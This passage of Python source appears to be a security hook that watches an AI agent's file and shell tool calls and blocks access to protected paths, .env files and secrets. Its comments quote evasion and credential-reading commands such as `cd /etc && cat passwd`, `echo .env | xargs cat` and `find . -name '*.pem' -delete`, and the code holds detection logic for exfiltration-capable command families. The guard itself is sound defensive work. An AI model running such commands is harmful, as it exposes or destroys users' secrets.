    args = list(it)
    if not FIND_WRITE_PREDICATES.intersection(args):
        return [(t, "r") for t in _extract_find_targets(iter(args))]
    # why: a write/exec predicate acts on every file the name glob matches, so
    # `find . -name '*.pem' -delete` must be checked as a write to `*.pem`.
    targets = _extract_find_targets(iter(args)) + _find_name_globs(args)
    return [(t, "w") for t in targets]


FIND_NAME_PREDICATES = frozenset(
    {"-name", "-iname", "-path", "-ipath", "-wholename", "-iwholename"}
)
FIND_REGEX_PREDICATES = frozenset({"-regex", "-iregex"})
_REGEX_TOKEN = re.compile(r"\\(.)|\.\*|\.|[\^$]")
# hazard: groups, alternation and quantifiers have no glob form; a regex using
# them collapses to "*" so the find is checked as touching every file. Checked
# escaped too: find's default Emacs syntax reads \( \| \{ as operators.
_REGEX_UNTRANSLATABLE = re.compile(r"[()|+?{}]")


def find_regex_to_glob(regex: str) -> str:
    r"""Turn a find -regex value into the glob it matches.

    Args:
        regex: Value given to -regex/-iregex.

    Returns:
        str: Glob form: `.*` -> `*`, `.` -> `?`, `\x` -> `x`, anchors dropped;
            "*" when the regex uses syntax a glob cannot express.
    """
    glob = _REGEX_TOKEN.sub(
        lambda m: m.group(1) or {".*": "*", ".": "?"}.get(m.group(0), ""), regex
    )
    if _REGEX_UNTRANSLATABLE.search(regex):
        return "*"
    return glob


def _find_name_globs(args: list[str]) -> list[str]:
    """Collect the glob values of find's name/path/regex predicates.

    Args:
        args: find's arguments after the `find` token.

    Returns:
        Globs given to -name/-iname/-path/-ipath/-wholename/-iwholename, plus
        -regex/-iregex values translated to globs.
    """
    globs = []
    it = iter(args)
    for arg in it:
        if arg in FIND_NAME_PREDICATES or arg in FIND_REGEX_PREDICATES:
            value = next(it, None)
            if value is None:
                continue
            globs.append(
                find_regex_to_glob(value) if arg in FIND_REGEX_PREDICATES else value
            )
    return globs


SOURCE_DEST_COMMANDS = frozenset({"cp", "rsync", "scp", "install"})


def _extract_source_dest_tagged(it: Iterator[str]) -> list[tuple[str, str]]:
    """Tag cp-like sources "r" and the destination "w".

    Args:
        it: Iterator positioned just after the command token.

    Returns:
        (target, mode) pairs; every target is "w" when a `-t` target
        directory may be in play, since the dest is then not the last arg.
    """
    args = list(it)
    targets = _extract_copy_like_targets(iter(args))
    target_dir_flag = any(
        a.startswith("--target-directory")
        or (a.startswith("-") and not a.startswith("--") and "t" in a[1:])
        for a in args
    )
    if target_dir_flag or len(targets) < 2:
        return [(t, "w") for t in targets]
    return [(t, "r") for t in targets[:-1]] + [(targets[-1], "w")]


_PRETAGGED_HANDLERS: dict[str, Callable[[Iterator[str]], list[tuple[str, str]]]] = {
    "eval": _extract_eval_targets,
    "xargs": _extract_xargs_targets,
    "find": _extract_find_tagged,
    **dict.fromkeys(SOURCE_DEST_COMMANDS, _extract_source_dest_tagged),
}

# invariant: checked in order; a command matching more than one group
# (impossible today, since the groups are disjoint) would only hit the first
_EXACT_NAME_HANDLERS: dict[str, Callable[[Iterator[str]], list[str]]] = {
    "docker": _extract_docker_targets,
    "git": _extract_git_targets,
}
_GROUP_HANDLERS: list[tuple[frozenset[str], Callable[[Iterator[str]], list[str]]]] = [
    (frozenset(NETWORK_COMMANDS), _extract_network_targets),
    (frozenset(RAW_SOCKET_COMMANDS), _extract_raw_socket_targets),
    (frozenset(PERM_COMMANDS), _extract_perm_targets),
    (frozenset(PERM_READONLY_COMMANDS), _extract_perm_readonly_targets),
    (
        frozenset(DESTRUCTIVE_COMMANDS | READ_COMMANDS | COPY_COMMANDS),
        _extract_copy_like_targets,
    ),
]


# hazard: xxd/openssl are in READ_COMMANDS but each has its own write flag
# (`xxd -r -o`, `openssl ... -out file`). _extract_copy_like_targets can't
# tell a flag's argument from a plain positional, so these stay "w".
_WRITE_CAPABLE_READ_COMMANDS = frozenset({"xxd", "openssl"})

# why: read-family targets need just "r", so a ":r" allowlist entry covers
# `cat`/`grep` as well as the Read tool. Every other family (copy,
# destructive, perm, network, raw-socket, redirection) needs "w" since its
# targets can overwrite, delete, or exfiltrate the path.
_READ_ONLY_COMMANDS = frozenset(READ_COMMANDS - _WRITE_CAPABLE_READ_COMMANDS)

# why: sed/awk/grep take a script/pattern as first positional (`sed -n '/## /,$p' f`),
# not a path; treating it as one denied ~100 real commands as "outside_project".
# Per command: short script flags ('f' = script from file), short non-path value
# flags, long script flags, long value flags.
_SCRIPT_COMMAND_SPEC: dict[str, tuple[str, str, frozenset[str], frozenset[str]]] = {
    "sed": (
        "ef",
        "l",
        frozenset({"--expression", "--file"}),
        frozenset({"--line-length"}),
    ),
    "grep": (
        "ef",
        "ABCmdD",
        frozenset({"--regexp", "--file"}),
        frozenset(
            {
                "--after-context",
                "--before-context",
                "--context",
                "--max-count",
                "--include",
                "--exclude",
                "--exclude-dir",
                "--label",
            }
        ),
    ),
    "awk": (
        "fe",
        "Fvi",
        frozenset({"--file", "--source"}),
        frozenset({"--field-separator", "--assign"}),
    ),
}

# hazard: sed's script can write (`w file`) or read (`r file`) files itself
_SED_FILE_COMMAND_RE = re.compile(r"(?:^|[;{}\n/])\s*([wWrR])\s+([^;}\n]+)")


@dataclass
class _ScriptArgs:
    """Mutable parse state for one sed/awk/grep invocation."""

    files: list[str] = field(default_factory=list)
    scripts: list[str] = field(default_factory=list)
    first_positional: str | None = None
    script_given: bool = False
    write: bool = False


def _parse_script_long_flag(
    cmd: str, arg: str, it: Iterator[str], st: _ScriptArgs
) -> None:
    """Consume one `--long[=value]` flag of sed/awk/grep."""
    _, _, long_script, long_value = _SCRIPT_COMMAND_SPEC[cmd]
    name, eq, val = arg.partition("=")
    if name == "--in-place":
        st.write = True
    elif name in long_script:
        st.script_given = True
        value = val if eq else next(it, "")
        (st.files if name == "--file" else st.scripts).append(value)
    elif name in long_value and not eq:
        next(it, None)


def _parse_script_short_flags(
    cmd: str, arg: str, it: Iterator[str], st: _ScriptArgs
) -> None:
    """Consume one bundled short-flag token (`-ne`, `-i.bak`, `-F/`) of sed/awk/grep."""
    script_letters, value_letters, _, _ = _SCRIPT_COMMAND_SPEC[cmd]
    letters = arg[1:]
    for idx, ch in enumerate(letters):
        rest = letters[idx + 1 :]
        if cmd == "sed" and ch == "i":
            st.write = True
            return
        if ch in script_letters:
            st.script_given = True
            value = rest or next(it, "")
            (st.files if ch == "f" else st.scripts).append(value)
            return
        if ch in value_letters:
            value = rest or next(it, "")
            if cmd == "awk" and ch == "i":
                _apply_awk_include(value, st)
            return


def _apply_awk_include(value: str, st: _ScriptArgs) -> None:
    """Record gawk's `-i` value: `inplace` edits files, anything else is read."""
    if value == "inplace":
        st.write = True
    else:
        st.files.append(value)


def _script_refs(cmd: str, scripts: list[str]) -> list[tuple[str, str]]:
    """Pull file references out of sed/awk script text."""
    refs: list[tuple[str, str]] = []
    for script in scripts:
        if cmd == "sed":
            refs.extend(
                (m.group(2).strip(), "w" if m.group(1) in "wW" else "r")
                for m in _SED_FILE_COMMAND_RE.finditer(script)
            )
        elif cmd == "awk":
            # hazard: awk can `print > "file"` or getline from one; mode
            # unknown, so stay strict
            refs.extend((ref, "w") for ref in extract_inline_code_refs(script))
    return refs


def _extract_script_command_targets(
    cmd: str, it: Iterator[str]
) -> list[tuple[str, str]]:
    """Collect (target, mode) pairs from sed/awk/grep, skipping the script/pattern arg.

    Args:
        cmd: "sed", "awk" or "grep".
        it: Iterator positioned just after the command token.

    Returns:
        Input files ("w" when editing in place, else "r") plus file refs
        found inside a sed/awk script.
    """
    st = _ScriptArgs()
    positional_only = False
    for arg in it:
        if arg in SHELL_OPERATORS:
            break
        if positional_only or arg == "-" or not arg.startswith("-"):
            if st.first_positional is None:
                st.first_positional = arg
            else:
                st.files.append(arg)
        elif arg == "--":
            positional_only = True
        elif arg.startswith("--"):
            _parse_script_long_flag(cmd, arg, it, st)
        else:
            _parse_script_short_flags(cmd, arg, it, st)

    # invariant: with -e/-f the first positional is a file, not the script
    if st.first_positional is not None:
        if st.script_given:
            st.files.insert(0, st.first_positional)
        else:
            st.scripts.append(st.first_positional)

    mode = "w" if st.write else "r"
    return [(f, mode) for f in st.files if f] + _script_refs(cmd, st.scripts)


def _resolve_untagged_targets(cmd: str, it: Iterator[str]) -> list[str]:
    """Route cmd to its plain-string target extractor, if any.

    Args:
        cmd: The command's basename.
        it: Iterator positioned just after the command token.

    Returns:
        That family's extracted targets, or an empty list if cmd matches
        no known family.
    """
    handler = _EXACT_NAME_HANDLERS.get(cmd)
    if handler is not None:
        return handler(it)
    for group, group_handler in _GROUP_HANDLERS:
        if cmd in group:
            return group_handler(it)
    return []


def _dispatch_command_targets(cmd: str, it: Iterator[str]) -> list[tuple[str, str]]:
    """Route to the first matching per-command-family target extractor.

    Args:
        cmd: The command's basename.
        it: Iterator positioned just after the command token.

    Returns:
        (target, mode) pairs for that family's extracted targets.
        Interpreters and eval/xargs come back already mode-tagged (their
        own extractors compute the real mode per target, e.g. a write
        redirect inside `bash -c "... > file"` stays "w" even though the
        outer command is an interpreter) — never re-tagged here. Every
        other family gets a single fixed mode: "r" for read-only families
        (read commands), "w" otherwise (copy, destructive, perm, network,
        raw-socket, redirection — their targets can overwrite, delete, or
        exfiltrate the path). Empty list if cmd matches no known family.
    """
    pretagged = _PRETAGGED_HANDLERS.get(cmd)
    if pretagged is not None:
        return pretagged(it)
    if cmd in INTERPRETER_COMMANDS:
        return _extract_interpreter_targets(cmd, it)
    if cmd in _SCRIPT_COMMAND_SPEC:
        return _extract_script_command_targets(cmd, it)

    mode = "r" if cmd in _READ_ONLY_COMMANDS else "w"
    targets = _resolve_untagged_targets(cmd, it)
    return [(t, mode) for t in targets]


# hazard: redirect operator forms shlex can hand back glued to their target with no
# separating space (`>/etc/foo`, `2>&log`, `>>file`, `&>file`) — a plain
# `tok in REDIRECT_OPERATORS` equality check only catches the spaced form
# and silently drops the glued one, which never reaches is_allowed() at all
_REDIRECT_PREFIX_RE = re.compile(r"^(?:\d*>>?|&>>?|\d*<<?)(?!\()")


def _extract_redirection_targets(tokens: list[str]) -> list[str]:
    """Collect `>`/`>>`/`<`/`<<` redirection targets, regardless of command.

    Handles both the spaced form (`>`, `file` as two tokens) and the form
    shlex hands back glued together with no space (`>file` as one token,
    optionally fd-prefixed like `2>file` or `&>file`).

    Args:
        tokens: The shlex-tokenized argv of one command segment.

    Returns:
        The token immediately following each redirection operator, or the
        trailing part of a glued operator+target token.
    """
    targets = []
    for i, tok in enumerate(tokens):
        if tok in HEREDOC_OPERATORS:
            continue
        if tok in REDIRECT_OPERATORS or tok in INPUT_REDIRECT_OPERATORS:
            nxt = tokens[i + 1] if i + 1 < len(tokens) else None
            if nxt is not None and nxt not in SHELL_OPERATORS:
                targets.append(nxt)
            continue
        glued = _glued_redirect_target(tok)
        if glued is not None:
            targets.append(glued)
    return [t for t in map(_strip_fd_dup, targets) if t]


# why: `<<EOF` / `<<- EOF` name a heredoc delimiter and `<<<` a literal
# string, never a file; treating them as targets denied heredocs after `cd`.
HEREDOC_OPERATORS = frozenset({"<<", "<<-", "<<<"})
_FD_DUP_RE = re.compile(r"&(\d+|-)")


def _strip_fd_dup(target: str) -> str | None:
    """Drop fd duplication (`2>&1` → "&1"); unwrap `>&file` to "file".

    Args:
        target: A redirection target as extracted.

    Returns:
        The file target, or None when it only names a file descriptor.
    """
    if _FD_DUP_RE.fullmatch(target):
        return None
    return target[1:] if target.startswith("&") else target


def _glued_redirect_target(tok: str) -> str | None:
    """Pull a target out of a redirect+target token with no space, if any.

    Args:
        tok: A single shlex token, e.g. `>file` or `2>&log`.

    Returns:
        The part after the redirect prefix, or None if tok isn't one (or
        is a glued heredoc/herestring like `<<EOF`).
    """
    if tok.startswith("<<"):
        return None
    m = _REDIRECT_PREFIX_RE.match(tok)
    if m and m.end() < len(tok):
        return tok[m.end() :]
    return None


def _without_redirections(tokens: list[str]) -> list[str]:
    """Drop redirection operators, their targets and heredoc delimiters.

    Args:
        tokens: The shlex-tokenized argv of one command segment.

    Returns:
        The argv a command actually receives.
    """
    # why: already covered by _extract_redirection_targets; left in, `<<EOF`
    # and `2>/dev/null` reach the command's own extractor as fake file args.
    args: list[str] = []
    skip_next = False
    for tok in tokens:
        if skip_next:
            skip_next = False
        elif tok in REDIRECT_OPERATORS | INPUT_REDIRECT_OPERATORS | HEREDOC_OPERATORS:
            skip_next = True
        elif not (tok.startswith("<<") or _glued_redirect_target(tok)):
            args.append(tok)
    return args


def extract_targets_from_tokens(tokens: list[str]) -> list[tuple[str, str]]:
    """Extract file arguments from a single tokenized command.

    Args:
        tokens: The shlex-tokenized argv of one command segment.

    Returns:
        (target, mode) pairs: redirection targets always need "w"; a
        command-family target's mode comes from _dispatch_command_targets.
    """
    targets = [(t, "w") for t in _extract_redirection_targets(tokens)]
    it = iter(_without_redirections(tokens))
    for token in it:
        cmd = os.path.basename(token)
        targets.extend(_dispatch_command_targets(cmd, it))
        break
    return targets


CD_COMMANDS = frozenset({"cd", "pushd"})


def _tokenize_segment(segment: str) -> list[str]:
    """Shlex-split one command segment with its $(...) spans neutralized.

    Args:
        segment: One operator-separated command segment.

    Returns:
        The segment's argv tokens.
    """
    # why: nested $(...) / `...` / <(...) are scanned separately in
    # extract_file_targets; left raw, `cat $(echo .env)` shlex-splits into
    # garbage tokens and `grep x <(sed -n '/a/p' f)` makes the sed script a path.
    neutralized = PROCESS_SUBSTITUTION_RE.sub(
        "__PROCSUB__", neutralize_subshells(segment)
    )
    try:
        return shlex.split(neutralized)
    except ValueError:
        return neutralized.split()


def _cd_destination(cwd: str | None, args: list[str]) -> str | None:
    """Return the directory a `cd`/`pushd` moves to, or None if unknowable.

    Args:
        cwd: Directory tracked so far, None meaning the hook's own cwd.
        args: The cd command's arguments.

    Returns:
        The absolute destination; None for `cd -` (previous dir unknown).
    """
    positional = [a for a in args if not a.startswith("-") or a == "-"]
    if not positional:
        return str(Path.home())
    if positional[0] == "-":
        return None
    dest = os.path.expanduser(_expand_dirstack(expand_env_vars(positional[0]), cwd))
    return os.path.join(cwd or os.getcwd(), dest)


DIRSTACK_TILDE_RE = re.compile(r"^~([+-]?)(\d*)(?=/|$)")


def _expand_dirstack(target: str, cwd: str | None) -> str:
    """Resolve bash's ~+ (PWD) and fail closed on ~- / ~N / ~+N / ~-N.

    Args:
        target: A file-like target as written in the command.
        cwd: Directory from a preceding `cd`, or None.

    Returns:
        The target with ~+ replaced by the current dir; an unknowable
        directory-stack prefix replaced by a root-anchored path.
    """
    m = DIRSTACK_TILDE_RE.match(target)
    if not m or (not m.group(1) and not m.group(2)):
        return target
    rest = target[m.end() :]
    if m.group(1) == "+" and not m.group(2):
        return (cwd or os.getcwd()) + rest
    # hazard: OLDPWD and the dir stack are unknowable here; anchoring at / puts
    # the target outside the project so the boundary check denies it.
    return "/" + target


def _rebase(target: str, cwd: str | None) -> str:
    """Join a relative target onto the tracked cd directory.

    Args:
        target: A file-like target as written in the command.
        cwd: Directory from a preceding `cd`, or None.

    Returns:
        The target, made absolute against cwd when it is relative.
    """
    target = _expand_dirstack(target, cwd)
    if not cwd or not target or target.startswith(("/", "~", "$")):
        return target
    return os.path.join(cwd, target)


def extract_file_targets(command: str) -> list[tuple[str, str]]:
    """Extract file arguments from common read/copy commands.

    Covers chained subcommands and command substitutions ($(...) / `...`).

    Args:
        command: Raw shell command text from the Bash tool call.

    Returns:
        (target, mode) pairs found across the command and its subshells;
        mode is "w" (write/destroy), "r" (read) or "x" (run a script) — see
        _dispatch_command_targets.
    """
    targets: list[tuple[str, str]] = []

    main_commands = split_on_operators(command, protect_exec=True)
    nested_commands: list[str] = []
    for sub in extract_subshells(command):
        nested_commands.extend(split_on_operators(sub, protect_exec=True))
    for m in PROCESS_SUBSTITUTION_RE.finditer(command):
        nested_commands.extend(split_on_operators(m.group(1), protect_exec=True))

    # why: `cd sub && cat ../f` must resolve against sub, not the hook's cwd —
    # ignoring it both denied in-project reads and let `cd /etc && cat passwd`
    # resolve inside the project. Nested subshell segments keep the hook cwd.
    for segments, track_cd in ((main_commands, True), (nested_commands, False)):
        cwd: str | None = None
        for sub in segments:
            if is_shell_structural(sub) or is_standalone_assignment(sub):
                continue
            tokens = _tokenize_segment(sub)
            if track_cd and tokens and tokens[0] in CD_COMMANDS:
                cwd = _cd_destination(cwd, tokens[1:])
                continue
            targets.extend(
                (_rebase(t, cwd), mode)
                for t, mode in extract_targets_from_tokens(tokens)
            )

    # hazard: eval/xargs can smuggle a target through stdin the per-subcommand
    # tokenizer can't resolve (e.g. `echo .env | xargs cat`) — fall back to a
    # whole-line keyword scan. Kept strict ("w"): this fallback can't tell
    # read from write, so it must not be waivable by a ":rx"-only entry.
    if re.search(r"\b(eval|xargs)\b", command):
        try:
            words = shlex.split(command)
        except ValueError:
            words = command.split()
        targets.extend(
            (word, "w")
            for word in words
            if any(kw in word for kw in PROTECTED_KEYWORDS)
        )

    # why: a leading ~ is the home dir; unexpanded it resolves to <cwd>/~ and
    # passes as in-project. shlex already dropped quotes, so a quoted '~/x'
    # expands too: stricter than the shell, fails closed.
    return [(os.path.expanduser(expand_env_vars(t)), mode) for t, mode in targets]


ENV_KEY_LINE_RE = re.compile(r"^\s*(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=(.*)$")


def _closes_quote(text: str, quote: str) -> bool:
    """True if text holds an unescaped closing quote char.

    Args:
        text: Text after the opening quote.
        quote: The opening quote character: ', " or `.

    Returns:
        Whether the quoted value ends within text.
    """
    # why: consume escape pairs so `\\"` closes and `\'` does not
    return re.match(rf"(?:[^{quote}\\]|\\.)*{quote}", text) is not None


def env_key_summary(path: str) -> str:
    """List dotenv key names with a set/empty flag, never their values.

    Lines inside an open multiline quoted value are skipped, so a PEM or
    base64 continuation line like "MIIabc=" never surfaces as a key name.

    Args:
        path: Resolved path of the dotenv file.

    Returns:
        Comma-separated "NAME (set|empty)" entries; empty string if none.
    """
    keys: list[str] = []
    open_quote = ""
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            if open_quote:
                if _closes_quote(line, open_quote):
                    open_quote = ""
                continue
            m = ENV_KEY_LINE_RE.match(line)
            if not m:
                continue
            name, raw = m.group(1), m.group(2)
            value = raw.strip()
            if value[:1] in ("'", '"', "`") and not _closes_quote(value[1:], value[0]):
                open_quote = value[0]
            # why: an empty quoted value reads as blank; dotenv treats `#` as a
            # comment only after whitespace, so `A=#x` is set
            rest = re.sub(r"^\s*(?:''|\"\"|``)", " ", raw)
            empty = not rest.strip() or re.match(r"\s+#", rest) is not None
            keys.append(f"{name} ({'empty' if empty else 'set'})")
    return ", ".join(keys)


def _env_keys_note(resolved: str) -> str:
    """Build the deny-reason suffix naming a dotenv file's keys.

    Args:
        resolved: Normalized, symlink-resolved path of the denied file.

    Returns:
        "; values hidden, keys defined: ..." or "" when keys can't be listed.
    """
    # hazard: this runs on the deny path; any exception here would exit 1,
    # which Claude Code treats as non-blocking and lets the read run.
    try:
        # invariant: names only for a regular file the boundary check admits;
        # MCP paths reach deny() before that check, and a FIFO would hang open().
        if os.path.isfile(resolved) and (
            is_within_project(resolved) or is_allowed(resolved, needs="r")
        ):
            keys = env_key_summary(resolved)
            return f"; values hidden, keys defined: {keys or 'none'}"
    except Exception:  # pylint: disable=broad-exception-caught
        logger.debug("Could not list keys of %s", resolved)
    return ""


def deny(file_path: str, pattern: str, source: str) -> None:
    """Emit a deny decision for a matched protected-pattern path and exit.

    Args:
        file_path: The offending path as originally seen in the tool call.
        pattern: The PROTECTED_PATTERNS entry that matched.
        source: Short tag identifying which check triggered the deny.
    """
    resolved = normalize(expand_env_vars(file_path))
    if pattern == "outside_project":
        # why: agents retried variations of the same command when the reason
        # was just "outside_project"; naming the resolved path exposes
        # symlinks and points at the real fix.
        fix = (
            "nobody can allow it during this run, so report it as BLOCKED if the "
            "task needs it (PROTECT_FILES_EXTRA_ALLOWED, exported before launch)."
            if autonomous_mode()
            else "if access is intended, ask the user to add it to "
            "PROTECT_FILES_EXTRA_ALLOWED (exported before launching Claude Code)."
        )
        reason = (
            f"outside_project: path resolves to {resolved}, outside "
            f"{CLAUDE_PROJECT_DIR}. Do not retry variations; {fix}"
        )
    else:
        reason = f"matches protected pattern '{pattern}'"
        if pattern in ENV_PATTERNS:
            reason += _env_keys_note(resolved)
        if resolved != file_path:
            reason += f" (resolved: {resolved})"
    print(  # noqa: T201 - hook protocol: decision JSON goes on stderr
        json.dumps(
            {"decision": "deny", "file": file_path, "source": source, "reason": reason}
        ),
        file=sys.stderr,
    )
    logger.debug("Denied '%s' (%s) due to pattern '%s'", file_path, source, pattern)
    sys.exit(2)


def deny_secret(file_path: str, findings: list[dict]) -> None:
    """Emit a deny decision for detected secrets in a file and exit.

    Args:
        file_path: The scanned file's path.
        findings: Secret findings from detect-secrets or the regex fallback.
    """
    types = ", ".join(sorted({f["type"] for f in findings}))
    lines = sorted(
        {f["line_number"] for f in findings if "line_number" in f}
        | {f["line"] for f in findings if "line" in f}
    )
    location = f" at line(s) {', '.join(map(str, lines))}" if lines else ""
    print(  # noqa: T201 - hook protocol: decision JSON goes on stderr
        json.dumps(
            {
                "decision": "deny",
                "file": file_path,
                "source": "secret_scan",
                "reason": (
                    f"potential secret detected ({types}){location}. "
                    "If this is a false positive or test fixture, add "
                    "`# pragma: allowlist secret` on the flagged line (or "
                    "the line above it) to bypass."
                ),
            }
        ),
        file=sys.stderr,
    )
    logger.debug("Denied '%s' — secrets found: %s", file_path, findings)
    sys.exit(2)


def _check_write_content(tool_input: Mapping, tool_name: str, file_path: str) -> None:
    """Deny a Write/Edit whose new content carries a secret.

    Reads are covered after the fact by scan_secrets_output.py (redaction);
    writes must be blocked before the secret lands on disk.

    Args:
        tool_input: The tool call's input mapping.
        tool_name: The tool name.
        file_path: The target file path.
    """
    key = {"Write": "content", "Edit": "new_string"}.get(tool_name)
    content = get_by_key(tool_input, key) if key else None
    if not isinstance(content, str) or not content:
        return
    findings = scan_content_for_secrets(content, file_path, logger)
    if findings:
        deny_secret(file_path, findings)


# ─────────────────────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────────────────────


WRITE_TOOLS = {"Write", "Edit", "NotebookEdit"}


def _check_direct_file_access(tool_input: Mapping, tool_name: str) -> str | None:
    """Deny direct Read/Write/Edit/NotebookEdit/Grep/Glob access to protected paths.

    Args:
        tool_input: The tool call's input mapping.
        tool_name: The tool name, used to tell a write (Write/Edit/
            NotebookEdit) from a read (Read/Grep/Glob) so a ":r" allowlist
            entry only waives the boundary check for the latter.

    Returns:
        The resolved file_path if one was present in tool_input, else None.
    """
    # Grep/Glob use "path" instead of "file_path" — without this, a search
    # scoped to a protected file/dir (e.g. Grep pattern=".*" path=".env")
    # never hits any check below and its contents leak straight through.
    file_path = (
        get_by_key(tool_input, "file_path")
        or get_by_key(tool_input, "notebook_path")
        or get_by_key(tool_input, "path")
    )
    if not file_path:
        return None

    # hazard: a file_path built from an env var (e.g. "$AI_PROJECT_ROOT_DIR/x")
    # otherwise stays a literal "$VAR/..." string — normalize() then resolves
    # it relative to cwd, never matching a PROTECTED_PATTERNS glob built from
    # the real absolute path.
    norm = normalize(expand_env_vars(file_path))
    allowed = is_allowed(norm, needs="w" if tool_name in WRITE_TOOLS else "r")

    # allowlist only waives the project-boundary check (e.g. /tmp/**),
    # never the protected-pattern check — a secret is a secret anywhere
    if not allowed and not is_within_project(norm):
        deny(file_path, "outside_project", "path_escape")

    blocked, pattern = matches_pattern(norm, "w" if tool_name in WRITE_TOOLS else "r")
    if blocked:
        deny(file_path, pattern, "file_path")

    logger.debug("Allowed file access: %s", file_path)
    return file_path


def _check_mcp_string_args(
    tool_input: Mapping, tool_name: str, file_path: str | None
) -> None:
    """Scan a non-allowlisted MCP tool's arbitrary string args for protected refs.

    Args:
        tool_input: The tool call's input mapping.
        tool_name: The tool name.
        file_path: The file_path resolved by _check_direct_file_access, if any.
    """
    # Non-allowlisted MCP tools with unrecognized path arg names (e.g.
    # serena's "relative_path") skip the direct-file-access check entirely
    # since it only looks at file_path/notebook_path/path — the request
    # would sail through with zero inspection otherwise. Scan every string
    # leaf in tool_input as a candidate path/content instead of relying on
    # a fixed key list, since MCP servers don't share a param-naming contract.
    if not (tool_name and tool_name.startswith("mcp__") and not file_path):
        return

    for candidate in iter_string_leaves(tool_input):
        norm = normalize(candidate)
        blocked, pattern = matches_pattern(norm)
        if blocked:
            deny(candidate, pattern, "mcp_arg")

        if not os.path.isfile(norm):
            continue
        if not is_allowed(norm, needs="r") and not is_within_project(norm):
            deny(candidate, "outside_project", "mcp_path_escape")


def _check_shell_command(tool_input: Mapping) -> None:
    """Deny a Bash command that reads, copies, or exfiltrates a protected path.

    Args:
        tool_input: The tool call's input mapping.
    """
    command = get_by_key(tool_input, "command")
    if not command:
        return

    targets = extract_file_targets(command)
    targets = expand_targets(targets)

    for target, mode in targets:
        _check_shell_command_target(command, target, mode)


_COMMAND_SOURCE_BY_MODE = {
    "r": "command_read",
    "w": "command_write",
    "x": "command_exec",
}


def _check_shell_command_target(command: str, target: str, mode: str) -> None:
    """Deny one shell-command target that resolves to a protected path.

    Args:
        command: The raw shell command text, used only for the debug log.
        target: One file-like target extracted from command.
        mode: The access mode needed — "w" (write/destroy), "r" (read)
            or "x" (run a script), from extract_file_targets.
    """
    norm = normalize(target)
    allowed = is_allowed(norm, needs=mode)

    # allowlist only waives the project-boundary check (e.g. /tmp/**),
    # never the protected-pattern check — a secret is a secret anywhere
    if not allowed and not is_within_project(norm):
        deny(target, "outside_project", "command_path_escape")

    blocked, pattern = matches_pattern(norm, mode)
    if blocked:
        deny(target, pattern, _COMMAND_SOURCE_BY_MODE.get(mode, "command_read"))

    logger.debug("Allowed command: %s access: %s", command, target)


def main() -> None:
    """Run the PreToolUse hook: inspect the tool call and deny protected access."""
    try:
        payload = json.load(sys.stdin)
    except json.JSONDecodeError as e:
        logger.debug("Invalid JSON: %s", e)
        sys.exit(1)

    tool_name = get_by_key(payload, "tool_name")
    tool_input = get_by_key(payload, "tool_input")

    if is_allowlisted_mcp_tool(tool_name):
        logger.debug("Allowed MCP tool (allowlisted server): %s", tool_name)
        sys.exit(0)

    if not isinstance(tool_input, Mapping):
        sys.exit(0)
    tool_name = str(tool_name) if tool_name is not None else ""

    file_path = _check_direct_file_access(tool_input, tool_name)
    if file_path:
        _check_write_content(tool_input, tool_name, file_path)
    _check_mcp_string_args(tool_input, tool_name, file_path)
    _check_shell_command(tool_input)

    sys.exit(0)


if __name__ == "__main__":
    main()
